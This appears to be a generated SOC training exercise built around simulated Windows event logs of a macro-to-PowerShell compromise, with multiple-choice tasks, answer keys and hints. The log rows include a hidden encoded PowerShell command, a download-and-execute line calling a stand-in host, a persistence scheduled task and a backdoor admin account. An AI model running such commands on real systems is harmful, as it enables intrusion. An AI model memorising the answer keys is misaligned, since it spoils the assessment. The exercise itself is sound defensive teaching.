# 3. Windows, EDR & PowerShell Investigation: Suspicious PowerShell on WS-HR-085

Code: `win-ps@1/20251/2` · template win-ps@1 · variant task · self-check: passed

The SIEM correlated a new admin account with a service install on SRV-SQL-01. Hollis Manufacturing requires a service desk ticket for every new account.

## Exhibit A: SIEM: Windows events from workstations and servers (times UTC)

```text
 1  time                 host        channel     EventID  user           detail
 2  -------------------  ----------  ----------  -------  -------------  -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
 3  2025-04-22 10:40:39  WS-HR-085   Security    4624     ines.kowalski  Logon type 2 | Source: local console
 4  2025-04-22 10:50:46  WS-IT-085   Security    4720     helpdesk.ops   Account created: sam.moreau
 5  2025-04-22 11:23:04  WS-HR-085   Security    4624     ines.kowalski  Logon type 2 | Source: local console
 6  2025-04-22 11:31:03  WS-HR-085   Security    4624     ines.kowalski  Logon type 2 | Source: local console
 7  2025-04-22 11:39:11  WS-HR-085   Security    4688     ines.kowalski  New process: WINWORD.EXE | Parent: explorer.exe | Cmd: WINWORD.EXE /n Invoice_0412.docm
 8  2025-04-22 11:39:39  WS-HR-085   Security    4688     ines.kowalski  New process: powershell.exe | Parent: WINWORD.EXE | Cmd: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA...
 9  2025-04-22 11:39:41  WS-HR-085   PowerShell  4104     ines.kowalski  ScriptBlock: IEX (New-Object Net.WebClient).DownloadString('http://login-portal.invalid/s.ps1')
10  2025-04-22 11:40:19  WS-HR-085   Security    4698     ines.kowalski  Task created: \Microsoft\Windows\UpdateCheck | Action: powershell.exe -w hidden -f C:\Users\Public\upd.ps1
11  2025-04-22 11:42:31  WS-HR-085   Security    4720     ines.kowalski  Account created: helpdesk01
12  2025-04-22 11:42:38  WS-HR-085   Security    4732     ines.kowalski  Member added: helpdesk01 | Group: Administrators
13  2025-04-22 11:48:14  WS-HR-085   Security    4688     ines.kowalski  New process: OUTLOOK.EXE | Parent: explorer.exe
14  2025-04-22 11:49:09  SRV-SQL-01  Security    4624     ines.kowalski  Logon type 3 | Source: 172.20.4.85 (WS-HR-085)
15  2025-04-22 11:49:09  SRV-SQL-01  Security    4672     ines.kowalski  Special privileges assigned to new logon
16  2025-04-22 11:49:14  SRV-SQL-01  System      7045     SYSTEM         Service installed: wupdsvc | Path: C:\Windows\Temp\wupdsvc.exe | Start: demand
17  2025-04-22 12:20:34  WS-HR-085   Security    4624     ines.kowalski  Logon type 2 | Source: local console
18  2025-04-22 12:27:44  SRV-SQL-01  Security    4624     svc_web        Logon type 3 | Source: SRV-APP-01
19  2025-04-22 12:36:11  SRV-SQL-01  Security    4624     svc_web        Logon type 3 | Source: SRV-APP-03
```

## Exhibit B: Known administrative activity this week

```text
 1  Activity      Details
 2  ------------  -------------------------------------------------------------------------------------
 3  SCCM client   Runs C:\Windows\CCM\SystemTemp\inventory.ps1 as SYSTEM every hour on all workstations
 4  Backups       svc_backup logs on to file and app servers from SRV-BKP-01 (type 3)
 5  Service desk  REQ-64001: create account sam.moreau (new starter), requested by HR
```

## Task 1 (single, 1 pt, Encoded PowerShell)

Which event in Exhibit A shows the malicious code first executing?

- Line 8: PowerShell started by Word
- Line 7: Word opening a macro-enabled .docm file
- Line 10: scheduled task created
- Line 16: service installed on SRV-SQL-01

**Key:** Line 8: PowerShell started by Word

**Why:** A new process has been created (4688) shows powershell.exe with -nop -w hidden -enc started by WINWORD.EXE. Office spawning hidden, encoded PowerShell is the classic macro execution chain; the 4104 script block that follows shows the download.

**Per option / row:**
- Line 8: PowerShell started by Word: Correct: an Office application spawning hidden, encoded PowerShell is the malicious execution.
- Line 7: Word opening a macro-enabled .docm file: Opening the document is user activity; the malicious code runs in the PowerShell child process.
- Line 10: scheduled task created: This is persistence created after execution, not the initial execution.
- Line 16: service installed on SRV-SQL-01: The service install happens later, on the second host.

**Hints:** 1) Look at the Parent field of each process creation. 2) Which PowerShell command line is hidden and encoded?

**Takeaway:** Office parent + powershell -enc -w hidden = malicious execution.

Evidence: A:8,9

## Task 2 (multi, 1 pt, Persistence mechanisms)

Which TWO events establish persistence for the attacker? Select 2.

- 4698 on WS-HR-085: Task created: \Microsoft\Windows\UpdateCheck
- 4720 on WS-HR-085: Account created: helpdesk01
- 4720 on WS-IT-085: Account created: sam.moreau
- 4624 on SRV-SQL-01: Logon type 3
- 4672 on SRV-SQL-01: Special privileges assigned to new logon

**Key:** 4698 on WS-HR-085: Task created: \Microsoft\Windows\UpdateCheck, 4720 on WS-HR-085: Account created: helpdesk01

**Why:** The attacker left two ways back in: a scheduled task (4698) that relaunches upd.ps1, and a new local account (4720) placed in Administrators (4732). Both must be removed during eradication.

**Per option / row:**
- 4698 on WS-HR-085: Task created: \Microsoft\Windows\UpdateCheck: Correct: a scheduled task that relaunches the downloaded script survives reboots.
- 4720 on WS-HR-085: Account created: helpdesk01: Correct: helpdesk01 was created by the compromised user and added to Administrators, a backdoor account.
- 4720 on WS-IT-085: Account created: sam.moreau: sam.moreau was created by the service desk under REQ-64001 (Exhibit B), a legitimate new starter.
- 4624 on SRV-SQL-01: Logon type 3: A network logon is lateral movement, not persistence on the workstation.
- 4672 on SRV-SQL-01: Special privileges assigned to new logon: 4672 marks a privileged logon session; it creates nothing that survives a reboot.

**Hints:** 1) Which events create something that survives a reboot or logoff? 2) Check Exhibit B before calling an account creation malicious.

**Takeaway:** Expect more than one persistence mechanism; find them all before recovery.

Evidence: A:10,11,12

## Task 3 (single, 1 pt, Extracting IOCs)

Which network indicator should be blocked at the proxy, based on the decoded script block?

- login-portal.invalid
- SRV-SQL-01
- update.example.com
- SRV-BKP-01

**Key:** login-portal.invalid

**Why:** Event 4104 (script block logging) records the decoded PowerShell: it calls DownloadString on http://login-portal.invalid/s.ps1. That domain is the payload source and the indicator to block and hunt for.

**Per option / row:**
- login-portal.invalid: Correct: the 4104 script block downloads s.ps1 from login-portal.invalid.
- SRV-SQL-01: SRV-SQL-01 is the internal server the attacker moved to, not the download source.
- update.example.com: This domain does not appear in any event; it is a generic update host.
- SRV-BKP-01: SRV-BKP-01 is the backup server, used for documented nightly logons.

**Hints:** 1) Find the PowerShell 4104 event. 2) What URL does DownloadString fetch?

**Takeaway:** 4104 shows what encoded PowerShell actually did.

Evidence: A:9

## Task 4 (single, 1 pt, Lateral movement)

Where and how did the attacker move laterally?

- No lateral movement occurred; all activity is on one host
- SRV-SQL-01, via a network logon and a new service
- WS-HR-085, via a local console logon
- SRV-SQL-01, via the svc_backup network logon

**Key:** SRV-SQL-01, via a network logon and a new service

**Why:** On SRV-SQL-01, a logon type 3 from 172.20.4.85 by ines.kowalski gets special privileges (4672), and seconds later 7045 installs wupdsvc.exe from a temp folder. Remote service creation after an admin network logon is a classic lateral movement pattern.

**Per option / row:**
- No lateral movement occurred; all activity is on one host: Events on SRV-SQL-01 show a privileged network logon from the compromised workstation followed by a service install.
- SRV-SQL-01, via a network logon and a new service: Correct: a type 3 logon from WS-HR-085 with special privileges, then 7045 installing wupdsvc from C:\Windows\Temp.
- WS-HR-085, via a local console logon: A type 2 console logon is the user at their own desk, not movement to another host.
- SRV-SQL-01, via the svc_backup network logon: svc_backup logons come from SRV-BKP-01 and are documented nightly backups.

**Hints:** 1) Filter Exhibit A for SRV-SQL-01. 2) Which logon is followed by a service install?

**Takeaway:** Type 3 admin logon followed by 7045 on the same host = remote execution.

Evidence: A:14,15,16

## Walkthrough

1. Find the parent-child anomaly first: WINWORD.EXE spawning hidden, encoded PowerShell.
2. Read the 4104 script block: it downloads from login-portal.invalid.
3. List persistence: the autostart entry plus the new admin account.
4. Follow ines.kowalski to SRV-SQL-01: type 3 logon, 4672, then 7045.
5. Check Exhibit B before escalating SCCM scripts, backup logons or ticketed accounts: they are false positives.
